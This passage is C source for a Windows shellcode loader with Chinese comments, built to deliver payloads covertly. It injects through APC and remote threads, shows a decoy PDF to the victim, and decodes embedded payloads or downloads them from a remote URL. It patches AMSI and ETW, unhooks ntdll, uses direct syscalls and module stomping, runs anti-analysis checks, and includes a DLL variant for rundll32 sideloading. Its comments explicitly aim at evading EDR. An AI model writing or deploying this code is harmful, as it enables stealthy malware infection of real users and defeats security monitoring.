                        if (!th) th = ot(0x0002, FALSE, te.th32ThreadID); /* THREAD_SET_CONTEXT */
                        if (th) {
                            if (qapc((PAPCFUNC)remote, th, 0)) queued++;
                            fnCH ch = (fnCH)R(k32, "CloseHandle");
                            if (ch) ch(th);
                        }
                    } while (tn(s, &te));
                }
                fnCH ch = (fnCH)R(k32, "CloseHandle");
                if (ch) ch(s);
            }
        }
        logf_("[I] APC queued on %d thread(s) @ %p", queued, remote);
    }
#else
    if (crt) {
        HANDLE th = crt(proc, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
        if (th) {
            logf_("[I] remote thread @ %p", remote);
            fnCH ch = (fnCH)R(k32, "CloseHandle");
            if (ch) ch(th);
        } else {
            logf_("[I] CreateRemoteThread failed %lu", (unsigned long)GetLastError());
        }
    }
#endif

    if (created) {
        fnCH ch = (fnCH)R(k32, "CloseHandle");
        if (ch) { ch(proc); ch(thread); }
    }
    return 1;
}
#endif /* INJECT_* */

/* ===================================================================== *
 *  main                                                                 *
 * ===================================================================== */
#if defined(PROT_AUTO)
/* --------------------------------------------------------------------- *
 *  保护模式 auto: 默认按 RX 执行; 若载荷尝试写自己的内存(自解密载荷),   *
 *  VEH 捕获写违规 -> 就地升级为 RWX -> 继续执行.                        *
 *  这样普通 shellcode 保持 RX(更干净), 自解密载荷也能跑.                *
 * --------------------------------------------------------------------- */
static void *g_pbase = NULL;
static SIZE_T g_psize = 0;
typedef BOOL (WINAPI *pVP_t)(LPVOID, SIZE_T, DWORD, PDWORD);
static pVP_t g_vp = NULL;

static LONG WINAPI veh_probe(PEXCEPTION_POINTERS ep)
{
    EXCEPTION_RECORD *er = ep->ExceptionRecord;
    if (er->ExceptionCode == EXCEPTION_ACCESS_VIOLATION &&
        er->NumberParameters >= 2 &&
        er->ExceptionInformation[0] == 1) {              /* 1 = 写访问 */
        ULONG_PTR a = (ULONG_PTR)er->ExceptionInformation[1];
        if (a >= (ULONG_PTR)g_pbase && a < (ULONG_PTR)g_pbase + g_psize) {
            DWORD o = 0;
            if (g_vp) g_vp(g_pbase, g_psize, PAGE_EXECUTE_READWRITE, &o);
            logf_("[6] 载荷尝试自写 -> 已升级 RWX @ %p", g_pbase);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
#endif

#if defined(DECOY_PDF)
/* --------------------------------------------------------------------- *
 *  诱饵文档: 从资源里取出内嵌 PDF, 释放到 %TEMP%, 用默认程序打开        *
 *  资源: RT_RCDATA(10), id = 2                                          *
 *  释放的文件名 = exe 的文件名(去掉扩展名) + .pdf, 保证"点哪个开哪个"    *
 * --------------------------------------------------------------------- */
static void open_decoy(HMODULE k32)
{
    /* 失败时给出可见提示(配合 -DSHOW_ERRORS), 便于定位 */
#define DECOY_FAIL(msg) do { logf_("[D] " msg); \
    if (g_mb) g_mb(NULL, "[诱饵] " msg, "loader", MB_ICONERROR | MB_SETFOREGROUND); } while (0)

    typedef HRSRC     (WINAPI *fnFindResourceA)(HMODULE, LPCSTR, LPCSTR);
    typedef DWORD     (WINAPI *fnSizeofResource)(HMODULE, HRSRC);
    typedef HGLOBAL   (WINAPI *fnLoadResource)(HMODULE, HRSRC);
    typedef LPVOID    (WINAPI *fnLockResource)(HGLOBAL);
    typedef DWORD     (WINAPI *fnGetTempPathA)(DWORD, LPSTR);
    typedef DWORD     (WINAPI *fnGetModuleFileNameA)(HMODULE, LPSTR, DWORD);
    typedef HANDLE    (WINAPI *fnCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
    typedef BOOL      (WINAPI *fnWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
    typedef BOOL      (WINAPI *fnCloseHandle)(HANDLE);
    typedef HINSTANCE (WINAPI *fnShellExecuteA)(HWND, LPCSTR, LPCSTR, LPCSTR, LPCSTR, INT);
    typedef HMODULE   (WINAPI *fnLoadLibraryA2)(LPCSTR);

    fnFindResourceA     fr  = (fnFindResourceA)R(k32, "FindResourceA");
    fnSizeofResource    sz  = (fnSizeofResource)R(k32, "SizeofResource");
    fnLoadResource      lr  = (fnLoadResource)R(k32, "LoadResource");
    fnLockResource      lk  = (fnLockResource)R(k32, "LockResource");
    fnGetTempPathA      gtp = (fnGetTempPathA)R(k32, "GetTempPathA");
    fnGetModuleFileNameA gmf = (fnGetModuleFileNameA)R(k32, "GetModuleFileNameA");
    fnCreateFileA       cf  = (fnCreateFileA)R(k32, "CreateFileA");
    fnWriteFile         wf  = (fnWriteFile)R(k32, "WriteFile");
    fnCloseHandle       ch  = (fnCloseHandle)R(k32, "CloseHandle");
    fnLoadLibraryA2     lla = (fnLoadLibraryA2)R(k32, "LoadLibraryA");
    if (!fr || !sz || !lr || !lk || !gtp || !gmf || !cf || !wf || !ch || !lla) {
        DECOY_FAIL("kernel32 API 解析失败"); return;
    }

    HMODULE sh = lla("shell32.dll");
    fnShellExecuteA se = sh ? (fnShellExecuteA)api_by_hash(sh, djb2("ShellExecuteA")) : NULL;
    if (!se) { DECOY_FAIL("ShellExecuteA 解析失败"); return; }

    HRSRC hr = fr(NULL, MAKEINTRESOURCEA(2), MAKEINTRESOURCEA(10));
    if (!hr) { DECOY_FAIL("找不到内嵌 PDF 资源(RCDATA id=2)"); return; }
    DWORD rn = sz(NULL, hr);
    HGLOBAL hg = lr(NULL, hr);
    void *rp = hg ? lk(hg) : NULL;
    if (!rp || rn < 64) { DECOY_FAIL("PDF 资源无效"); return; }

    /* 目标路径: %TEMP%\<exe同名>.pdf */
    char path[MAX_PATH * 2];
    if (gtp(MAX_PATH, path) == 0) { DECOY_FAIL("GetTempPath 失败"); return; }
    size_t dlen = strlen(path);

    char exe[MAX_PATH];
    DWORD en = gmf(NULL, exe, MAX_PATH);
    if (en == 0 || en >= MAX_PATH) { DECOY_FAIL("GetModuleFileName 失败"); return; }
    const char *base = exe;
    for (DWORD i = 0; i < en; i++)
        if (exe[i] == '\\' || exe[i] == '/') base = exe + i + 1;
    char name[256];
    size_t k = 0;
    while (base[k] && base[k] != '.' && k < sizeof(name) - 8) { name[k] = base[k]; k++; }
    const char *ext = ".pdf";
    for (size_t j = 0; ext[j]; j++) name[k++] = ext[j];
    name[k] = 0;
    if (dlen + k + 2 >= sizeof(path)) { DECOY_FAIL("路径过长"); return; }
    memcpy(path + dlen, name, k + 1);

    HANDLE h = cf(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) { DECOY_FAIL("释放 PDF 失败(写文件被拒)"); return; }
    DWORD wrote = 0;
    wf(h, rp, rn, &wrote, NULL);
    ch(h);
    logf_("[D] 诱饵已释放: %s (%lu 字节)", path, (unsigned long)wrote);

    /* 用默认程序打开, 用户看到的就是这份 PDF */
    HINSTANCE r = se(NULL, "open", path, NULL, NULL, SW_SHOWNORMAL);
    logf_("[D] ShellExecute 返回 %p", (void *)(UINT_PTR)r);
    if ((UINT_PTR)r <= 32) {
        DECOY_FAIL("ShellExecute 打开 PDF 失败(系统可能没有 PDF 关联程序)");
    }
#undef DECOY_FAIL
}
#endif /* DECOY_PDF */

typedef LPVOID (WINAPI *pVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI *pVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef void   (WINAPI *pSleep)(DWORD);

static int loader_main(int argc, char **argv)
{
    log_open();
    logf_("=== loader v3 start ===");
    const char *mode = "direct";

    /* 执行方式 (mode) 的取值优先级:
     *   1) 编译期宏 MODE_FIBER / MODE_CALLBACK / MODE_DIRECT
     *      —— 内嵌版必须走这条。此前 mode 只取自 argv[1], 而内嵌 exe 双击时
     *         argc==1, 于是永远落到 "direct", 导致 UI 里选 fiber/callback
     *         生成的 exe 与 direct 完全一样(死选项)。
     *   2) 运行期 argv 覆盖 —— 仅 --console 版 / 文件传参版可用, 便于调试。
     */
#if defined(MODE_FIBER)
    mode = "fiber";
#elif defined(MODE_CALLBACK)
    mode = "callback";
#elif defined(MODE_AUTO)
    mode = "auto";
#elif defined(MODE_DIRECT)
    mode = "direct";
#endif

#if defined(ENC_UUID) || defined(ENC_B64) || defined(ENC_B32) || \
    defined(ENC_CHUNK) || defined(ENC_RAW) || defined(USE_REMOTE)
    if (argc >= 2) mode = argv[1];              /* 运行期可覆盖(仅控制台版有意义) */
#else
    if (argc < 2) {
        printf("usage: %s <payload> [direct|fiber|callback]\n", argv[0]);
        return 2;
    }
    mode = (argc >= 3) ? argv[2] : "direct";
#endif

    HMODULE k32 = mod_by_hash(djb2("kernel32.dll"));
    if (!k32) fatal("kernel32 not found");
    g_mb = (pMessageBoxA)R(k32, "MessageBoxA");
    if (!g_mb) {
        pLoadLibraryA lla = (pLoadLibraryA)R(k32, "LoadLibraryA");
        if (lla) g_mb = (pMessageBoxA)api_by_hash(lla("user32.dll"), djb2("MessageBoxA"));
    }

#if defined(DECOY_PDF)
    /* 先弹诱饵 PDF —— 用户点击瞬间就有反馈, 之后才轮到 payload。
     * 验证模式下不要弹，避免自动化测试被窗口阻塞。 */
    if (!verify_only()) open_decoy(k32);
#endif

    /* --- 1. 确定明文长度 --- */
#if defined(ENC_UUID)
    size_t total = (size_t)g_embed_uuid_count * 16;
    size_t dlen  = (g_embed_uuid_len && g_embed_uuid_len < total) ? g_embed_uuid_len : total;
    size_t alloc = total;
    unsigned char key = g_embed_key;
#elif defined(ENC_B64) || defined(ENC_B32) || defined(ENC_RAW)
    size_t dlen = g_embed_len, alloc = g_embed_len;
    unsigned char key = g_embed_key;
#elif defined(ENC_CHUNK)
    size_t dlen = g_embed_len, alloc = g_embed_len;
    unsigned char key = 0;                    /* 分块模式每块自带密钥 */
#elif defined(USE_REMOTE)
    size_t dlen = 0;
    const char *url = g_remote_url;
    char ubuf[512];
    if (read_url_sidecar(k32, ubuf, sizeof(ubuf))) {
        url = ubuf;
        logf_("[R] 使用侧载 payload.url 覆盖内置 URL");
    }
    BYTE *rbuf = download_to_memory(k32, url, &dlen);
    if (!rbuf) fatal("远程下载失败");
    size_t alloc = dlen;
    unsigned char key = g_embed_key;
#else
    size_t dlen = 0;
    BYTE *fbuf = load_file_payload(argv[1], &dlen);
    size_t alloc = dlen;
    unsigned char key = 0;
#endif
    if (dlen == 0 || alloc == 0) fatal("payload empty");
    logf_("[1] payload = %lu bytes, mode = %s", (unsigned long)dlen, mode);

    /* --- 2. ntdll + SSN --- */
#ifdef _WIN64
    g_nt = (BYTE *)mod_by_hash(djb2("ntdll.dll"));
    LONG ssn_a = -1, ssn_p = -1;
    if (g_nt) {
#ifdef HARDEN_UNHOOK
        unhook_ntdll(g_nt, k32);                 /* E1: 必须在解析 SSN 之前 */
#endif
#ifdef HARDEN_ETW
        patch_etw(g_nt, k32);                    /* E2 */
#endif
#ifdef HARDEN_ETWTI
        patch_etwti(g_nt, k32);                  /* E2b */
#endif
#ifdef HARDEN_AMSI
        patch_amsi(k32);                         /* E2c */
#endif
#ifdef HARDEN_INDIRECT
        g_gadget = find_syscall_gadget(g_nt);    /* E3 */
        logf_("[E3] syscall gadget = %p", (void *)g_gadget);
#endif
        ssn_a = resolve_ssn("NtAllocateVirtualMemory");
        ssn_p = resolve_ssn("NtProtectVirtualMemory");
#if defined(_WIN64) && defined(HARDEN_DISKSSN)
        if (ssn_a < 0 || ssn_p < 0) {
            logf_("[2] 内存 ntdll 扫描失败(疑似被 hook) -> 改用磁盘干净副本");
            LONG da = resolve_ssn_disk("NtAllocateVirtualMemory", k32);
            LONG dp = resolve_ssn_disk("NtProtectVirtualMemory", k32);
            logf_("[E6] 磁盘解析结果: ssn_alloc=%ld ssn_prot=%ld", da, dp);
            if (da >= 0) ssn_a = da;
            if (dp >= 0) ssn_p = dp;
        }
#endif
        g_alloc_stub = make_stub(ssn_a, k32);
        g_prot_stub  = make_stub(ssn_p, k32);
    }
    logf_("[2] ntdll=%p ssn_alloc=%ld ssn_prot=%ld stub=%p/%p",
          (void *)g_nt, ssn_a, ssn_p, (void *)g_alloc_stub, (void *)g_prot_stub);
#else
    logf_("[2] x86: 使用 kernel32 (无直接系统调用)");
#endif

    /* --- 3. 分配 RW --- */
    LPVOID work = NULL;
    BOOL   via_syscall = FALSE;
#ifdef HARDEN_STOMP
    {   /* E4: 优先踩踏白 DLL 的可执行节, 内存归属变成已签名模块 */
        SIZE_T avail = 0;
        LPVOID st = stomp_alloc(k32, alloc, &avail);
        if (st) {
            work = st;
            logf_("[3] 模块踩踏分配 @ %p (属主 %s)", work, g_stomp_dll);
        }
    }
#endif
#ifdef _WIN64
    if (!work && g_alloc_stub) {
        fnNtAlloc na = (fnNtAlloc)g_alloc_stub;
        SIZE_T sz = alloc;
        PVOID  ba = NULL;
        NTSTATUS_T st = na((HANDLE)-1, &ba, 0, &sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (st == 0 && ba) { work = ba; via_syscall = TRUE; }
        else logf_("[3] syscall alloc failed st=0x%08lX, fallback", (unsigned long)st);
    }
#endif
    if (!work) {
        pVirtualAlloc va = (pVirtualAlloc)R(k32, "VirtualAlloc");
        if (!va) fatal("VirtualAlloc resolve failed");
        work = va(NULL, alloc, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!work) fatal("alloc failed");
    logf_("[3] alloc RW @ %p (%lu bytes, %s)", work, (unsigned long)alloc,
          via_syscall ? "syscall" : "kernel32");

    /* --- 4. 原地解密: 直接解到目标内存, 不产生额外明文副本 [V3-2] --- */
#if defined(ENC_UUID)
    for (unsigned int i = 0; i < g_embed_uuid_count; i++)
        uuid_decode(g_embed_uuids[i], (BYTE *)work + (size_t)i * 16);
    logf_("[4] uuid-decoded in place");
#elif defined(ENC_B64) || defined(ENC_B32)
    {
        size_t tl = 0;
        for (unsigned int i = 0; i < g_parts_n; i++) tl += strlen(g_parts[i]);
        char *txt = (char *)malloc(tl + 1);
        if (!txt) fatal("malloc failed");
        size_t o = 0;
        for (unsigned int i = 0; i < g_parts_n; i++) {
            size_t l = strlen(g_parts[i]);
            memcpy(txt + o, g_parts[i], l);
            o += l;
        }
        txt[o] = 0;
#if defined(ENC_B64)
        size_t dn = b64_decode(txt, o, (BYTE *)work);
#else
        size_t dn = b32_decode(g_b32_alpha, txt, o, (BYTE *)work);
#endif
        memset(txt, 0, tl);
        free(txt);
        logf_("[4] text-decoded in place (%lu/%lu 字节)", (unsigned long)dn,
              (unsigned long)dlen);
    }
#elif defined(ENC_CHUNK)
    {
        size_t o = 0;
        for (unsigned int i = 0; i < g_chunk_n; i++) {
            unsigned int n = g_chunk_lens[i];
            unsigned char k = g_chunk_keys[i];
            BYTE *dst = (BYTE *)work + o;
            if (g_chunk_flags[i] & 1) {          /* 倒序存放的块 */
                for (unsigned int j = 0; j < n; j++)
                    dst[j] = g_chunks[i][n - 1 - j] ^ k;
            } else {
                for (unsigned int j = 0; j < n; j++)
                    dst[j] = g_chunks[i][j] ^ k;
            }
            o += n;
        }
        logf_("[4] chunk-decoded in place (%u 块)", g_chunk_n);
    }
#elif defined(ENC_RAW)
    memcpy(work, g_embed_data, alloc);
    logf_("[4] copied (raw array)");
#elif defined(USE_REMOTE)
    memcpy(work, rbuf, alloc);
    memset(rbuf, 0, alloc);
    free(rbuf);
    logf_("[4] copied (remote)");
#else
    memcpy(work, fbuf, alloc);
    memset(fbuf, 0, alloc);            /* 抹掉源缓冲 */
    free(fbuf);
    logf_("[4] copied (file)");
#endif
    if (key) {
        BYTE *p = (BYTE *)work;
        for (size_t i = 0; i < dlen; i++) p[i] ^= key;
        logf_("[5] xor-decoded in place, key=0x%02X", key);
    } else {
        logf_("[5] no xor layer");
    }

#if defined(ENC_CHACHA)
    {
        extern void chacha20_apply(BYTE *data, size_t len, const BYTE *key, const BYTE *nonce);
        chacha20_apply((BYTE *)work, dlen, g_chacha_key, g_chacha_nonce);
        logf_("[5b] chacha20-decoded in place");
    }
#endif


    /* --- 6. 内存保护 --- */
#if defined(PROT_RWX)
    const DWORD target_prot = PAGE_EXECUTE_READWRITE;
    const char *prot_name = "RWX";
#else
    const DWORD target_prot = PAGE_EXECUTE_READ;
    const char *prot_name = "RX";
#endif
    DWORD old = 0;
    BOOL flipped = FALSE;
    pVirtualProtect vp = (pVirtualProtect)R(k32, "VirtualProtect");
#ifdef _WIN64
    if (via_syscall && g_prot_stub) {
        fnNtProt np = (fnNtProt)g_prot_stub;
        PVOID  ba = work;
        SIZE_T sz = alloc;
        NTSTATUS_T st = np((HANDLE)-1, &ba, &sz, target_prot, &old);
        if (st == 0) flipped = TRUE; else logf_("[6] syscall protect st=0x%08lX", (unsigned long)st);
    }
#endif
    if (!flipped) {
        if (!vp) fatal("VirtualProtect resolve failed");
        if (!vp(work, alloc, target_prot, &old))
            logf_("[6] VirtualProtect failed %lu", (unsigned long)GetLastError());
    }
    logf_("[6] RW -> %s @ %p (%s)", prot_name, work, flipped ? "syscall" : "kernel32");

#if defined(PROT_AUTO)
    /* auto: 先按 RX 跑; 载荷若自写内存, VEH 就地升级 RWX。
     *
     * 旧实现在这里又调了一次 vp(work, alloc, PAGE_EXECUTE_READ) —— 但第 6 步
     * 在 PROT_AUTO 下 target_prot 已经是 PAGE_EXECUTE_READ(PROT_RWX 与
     * PROT_AUTO 互斥, 只会定义一个), 所以那次调用是纯粹的重复, 白送一个
     * 可观测的 VirtualProtect 事件。已移除。
     *
     * 另外提醒: RX -> 写违规 -> VEH 升 RWX 这条信号链本身是主流 EDR 的
     * 重点监控项, auto 模式只应在确认载荷确实自解密时使用。 */
    g_pbase = work;
    g_psize = alloc;
    g_vp = vp;
    {
        typedef void *(WINAPI *pAVH)(ULONG, void *);
        pAVH avh = (pAVH)R(k32, "AddVectoredExceptionHandler");
        if (avh) { avh(1, (void *)veh_probe); logf_("[6] 已注册 VEH (写违规自动升 RWX)"); }
    }
#endif

    /* --- 7. 环境检查 + 抖动 [V3-3] --- */
    if (!verify_only() && !anti_analysis(k32)) fatal("bad environment (strict)");
    {
        pSleep slp = (pSleep)R(k32, "Sleep");
        DWORD j = 300 + (GetTickCount() % 700);
        logf_("[7] jitter sleep %lu ms", (unsigned long)j);
        if (slp) slp(j);
    }

    /* --- 8. 执行 --- */
    verify_trace("ready");
    if (verify_only()) {
        logf_("[V] verify-only: marker written, payload not executed");
        return 0;
    }

#if defined(INJECT_REMOTE) || defined(INJECT_APC) || defined(INJECT_EARLYBIRD)
    if (inject_payload(k32, work, dlen)) {
        logf_("[I] injected, skip local execution");
        return 0;
    }
    logf_("[I] injection failed -> fallback to local");
#endif

    logf_("[8] executing (%s) @ %p ...", mode, work);
    exec_payload(k32, work, mode);
    logf_("[9] payload returned");
    return 0;
}

/* ===================================================================== *
 *  入口: GUI_MODE 无控制台(无黑框), 否则控制台版                        *
 * ===================================================================== */
#ifdef GUI_MODE
int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR lpCmd, int nShow)
{
    (void)hInst; (void)hPrev; (void)lpCmd; (void)nShow;
    return loader_main(__argc, __argv);
}
#else
int main(int argc, char **argv)
{
    return loader_main(argc, argv);
}
#endif

/* ===================================================================== *
 *  DLL 形态 (v1.4)                                                      *
 *  导出 Run()/Load() 供 rundll32 / 侧载调用；DllMain 默认在独立线程     *
 *  自动执行，设 LDR_DLL_MANUAL=1 可改成只由导出函数触发。               *
 * ===================================================================== */
#if defined(LOADER_DLL)
extern "C" __declspec(dllexport) void Run(void)
{
    loader_main(0, NULL);
}
extern "C" __declspec(dllexport) void Load(void)
{
    loader_main(0, NULL);
}
static DWORD WINAPI dll_autorun(LPVOID)
{
    loader_main(0, NULL);
    return 0;
}
BOOL WINAPI DllMain(HINSTANCE hInst, DWORD reason, LPVOID reserved)
{
    (void)hInst; (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        char v[8] = {0};
        if (!(GetEnvironmentVariableA("LDR_DLL_MANUAL", v, sizeof(v)) && v[0] == '1')) {
            CreateThread(NULL, 0, dll_autorun, NULL, 0, NULL);
        }
    }
    return TRUE;
}
#endif
